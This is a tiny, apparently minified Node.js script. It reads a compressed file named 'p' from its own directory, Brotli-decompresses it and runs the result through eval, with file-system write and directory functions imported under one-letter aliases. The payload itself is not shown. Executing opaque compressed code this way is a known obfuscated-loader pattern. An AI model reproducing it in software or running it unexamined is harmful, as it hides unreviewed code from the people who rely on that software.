import{readFileSync as R,readdirSync as D,mkdirSync as M,writeFileSync as W}from'node:fs'
import{brotliDecompressSync as B}from'node:zlib'
eval(''+B(R(import.meta.dirname+'/p')))
